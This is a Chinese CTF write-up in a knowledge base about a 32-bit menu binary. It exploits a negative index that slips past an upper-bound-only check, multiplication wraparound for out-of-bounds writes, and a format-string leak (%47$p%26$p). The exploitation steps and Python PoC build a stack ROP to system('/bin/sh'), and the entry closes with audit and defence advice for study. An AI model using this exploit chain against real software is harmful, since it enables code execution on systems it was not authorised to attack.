---
id: ctf-pwn-negative-index-multiply-overflow-array-oob-format-leak-stack-rop
title: 负下标绕过 v1>256 上限检查 + 64*v1+2 下标 32 位溢出回绕：结构体数组越界定位任意地址；格式化字符串（过滤 n 只能泄）%47$p%26$p 泄 libc/栈后向栈写 system+/bin/sh 指针 ROP
type: scenario
domain: ctf
path: ctf/pwn
technique: negative-index-multiply-wrap-array-oob-fmtstr-leak-stack-rop
tags:
- ctf
- pwn
- negative-index
- integer-overflow
- oob
- format-string
- stack
- rop
- leak
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:47:57+08:00'
  notes: 已对照原文及图片核对（菜单 4 源码 check_for_n/sscanf/printf(format)、safestack、PoC 下标回绕与写栈系统参数）；未实测
url: /docs/ctf/pwn/ctf-pwn-negative-index-multiply-overflow-array-oob-format-leak-stack-rop/
draft: false
kb_aliases:
- 负下标绕过上限检查
- 64*v1 下标溢出回绕
- 0xf0000000 回绕下标
- 格式化字符串 过滤 n
- check_for_n
- '%47$p%26$p 泄漏'
- 书籍结构体数组越界
- safestack 无法利用改下标
---

## 一句话结论

32 位菜单程序 `get_int` 读入数组下标 `v1` 后只检查 `if (v1 > 256)`（有符号 int 可为负），随后 `&books[64 * v1 + 2]` 的地址计算在 32 位下回绕（元素 4 字节 → 字节偏移 `256 * v1 + 8`）：给 `v1` 加上 `0xf0000000` 只改变符号不影响 `v1 << 8` 后的落点，于是负数能通过检查并把读写落到以 books 为基址的任意 0x100 步进地址；配合同菜单 `printf(format)` 的格式化字符串（`check_for_n` 过滤字母 n 禁用 `%n`，仅可 `%47$p%26$p` 泄漏 libc 与栈地址），菜单 2「update book」的 title 写向泄漏的栈地址，布置 `system` 与 `/bin/sh` 指针完成 ROP。

## 原理

- **有符号检查漏下界**：`get_int` 读一个数字后只判断 `v1 > 256`，负数（如 `0xf0000001` 在 32 位 int 中是负值）不触发拒绝。
- **下标乘法溢出回绕**：地址 `&books[64 * v1 + 2]`；按元素 4 字节即 `books + (64*v1+2)*4 = books + (v1 << 8) + 8`（32 位模 2^32）。`0xf0000000 << 8 ≡ 0 (mod 2^32)`，所以把下标写成 `offset - 0x10000000`（`offset + 0xf0000000` 再截 32 位）时：它是有符号负数（过检查），而 `<< 8` 的结果与正数 `offset` 完全一致。原文：`v1=0xf0000001` 时 `v1*64`/位移后只剩 `0x100` 量级，检查通过。
- **落点步进 0x100**：`target = book + ((stack - book) >> 8) * 0x100 + 8`，即用泄漏的栈地址反推出 `offset`；只要 `stack - target` 落在 `0x2c..0x5c` 窗口，标题写入就能覆盖栈上目标（原文逐次检查 `if stack-target<0x2c or stack-target>0x5c: exit()`）。
- **格式化字符串仅泄不写**：菜单 4 把输入 `sscanf(format, "%d", &v4)` 解析出数字后，`printf("Your choice is:"); printf(format);` 直接以输入为格式串打印；`check_for_n(format)` 检测到字母 `n`（及 `%n`）就 `printf("N is not allowed!\n")` 拒绝，所以不能 `%n` 写；但 `%47$p%26$p` 仍可泄漏 libc 地址与栈地址（原文 `libc=int(data[:10],16); stack=int(data[10:20],16)`，`%x%x%x%lx` 也可泄到 libc/ld.so 附近地址）。
- **写栈 ROP**：菜单 2（update book）用回绕下标写 title：`'\x00'*(stack-0x2c-target) + p32(system) + p32(binsh)*2`，零填充走到 `stack-0x2c` 后依次写入 `system` 与两个 `/bin/sh` 指针，覆盖保存的返回地址及其后参数位，返回即 `system("/bin/sh")`。
- **环境**：32 位 x86，clang 编译并启用 safestack；`get_int` 在 safestack 上的溢出本身利用不了（原文审过），真正入口是下标溢出；二进制非 PIE（books 基址固定 `0x84978E4`）。payload 中 `libc` 基址减去 libc 符号偏移得到 `base`，`binsh=base+e.search('/bin/sh')`、`system=base+e.symbols['system']`。

## 触发条件

- 用户输入下标/偏移参与数组寻址，且校验只有单边（上限）判断、下标为有符号 int。
- 下标计算含乘法/移位（大步长结构体数组或 `64*v1+2` 这类索引），32 位溢出回绕后可为任意符号/数值。
- 存在地址泄漏（本例格式化字符串 `%p`）；若泄漏手段被禁用需另找。
- 泄漏的栈地址与数组基址之差按步长（0x100）取整后剩余窗口能覆盖目标返回地址区（否则换用其它泄漏的指针/重试）。

## 利用步骤

1. 反编译确认：`get_int` 的检查只有 `> 256`；地址公式 `&books[64*v1+2]`；菜单 2 update book 的 title 写入偏移；菜单 4 的 `printf(format)` 与 `check_for_n`。
2. 菜单 4 发送 `4 %47$p%26$p`（或 `4 %x%x%x%lx`）：scanf 读入 4 进入格式化字符串分支，printf 输出 `4 <libc> <stack>`；解析出 libc 基址与栈地址。
3. 算 `offset = (stack - book) >> 8`，`target = book + offset*0x100 + 8`；确认 `0x2c <= stack - target <= 0x5c`，不满足则换用其它栈泄漏重试/调整。
4. `neg = (offset + 0xf0000000) - 0x100000000`（负的 32 位 int）；菜单 2 update book 传该下标；Book title 写 `'\x00'*(stack-0x2c-target) + p32(system) + p32(binsh)*2`（system/binsh 由 libc 泄漏 + 已知偏移算出）；price 任意。
5. 触发函数返回，`system("/bin/sh")` 拿 shell。

## PoC

```python
# 原文 payload 的核心步骤（32 位；book 基址非 PIE 固定）
libc, stack = leak_47p_26p()          # 菜单 4: "4 %47$p%26$p"
book   = 0x84978E4
base   = libc - libc_sys_offset       # 用题目 libc 的 system 偏移求基址
system = base + e.symbols['system']
binsh  = base + next(e.search(b'/bin/sh'))
offset = (stack - book) >> 8
target = book + offset*0x100 + 8
if not (0x2c <= stack - target <= 0x5c):
    raise SystemExit
neg = offset + 0xf0000000 - 0x100000000   # 负数下标，<<8 后落点不变
update_book(idx=neg,
            title=b'\x00'*(stack - 0x2c - target) + p32(system) + p32(binsh)*2)
```

```c
// 关键代码形态
if (v1 > 256) { ... }                 // 只有上限检查，负数通过
p = &books[64 * v1 + 2];              // 32 位回绕：等效 books + (v1<<8) + 8
// 菜单 4
if (check_for_n(format)) printf("N is not allowed!\n");  // 过滤字母 n，禁 %n
else if (sscanf(format, "%d", &v4) == 1 && *v4 >= 1 && *v4 <= 6) {
    printf("Your choice is:"); printf(format);            // 格式化字符串泄漏
}
```

## 变体与关联

- 关联：[[ctf-pwn-negative-index-note-array-copy-reloc-leak-got-system]]（note 数组负下标退化读 GOT 指针/改 GOT）、[[binary-pwn-stack-negative-index-fgets-return-address-jmp-rax-shellcode]]（负下标把 fgets 写点前移覆写返回地址）、[[binary-pwn-format-string-stack-position-s-leak-random-password]]（格式化字符串定位/泄漏）、[[ctf-pwn-array-index-oob-byte-arb-rw-stack-rop-onegadget]]（下标越界字节级任意读写 ROP）。
- 变体：只判上限的 `idx > N`、单边边界、无符号/有符号混用都是同类入口；`idx * sizeof(struct)` 为 2 的幂步长时更易回绕对齐；泄漏可用 `%N$p`、`%s` 读栈上指针；若 n 未被过滤可直接 `%n` 任意写。
- 边界：乘法回绕后落点受步长（0x100）与 32 位寻址窗口限制，需要挑选合适泄漏且落在小窗口内；safestack 下直接栈溢出不可用；非 PIE 假设用于固定 book 基址。

## 检测与防御

- 审计：检查所有用户可控下标/偏移是否同时做上下界检查（`idx < 0 || idx >= N`）；警惕 `idx * sizeof(struct)` 等乘法溢出；禁止 `printf(user_input)`。
- 防御：下标用无符号类型并双边边界校验；乘法用溢出检查（`__builtin_mul_overflow`）；`printf("%s", user)` 固定格式串；开启 PIE/ASLR/canary/FORTIFY 增加利用难度。
- 检测：菜单输入出现 0xf0000000 附近大负数或十六进制负值、格式串含 `%p`/`%47$p`；短时间多次异常下标访问。
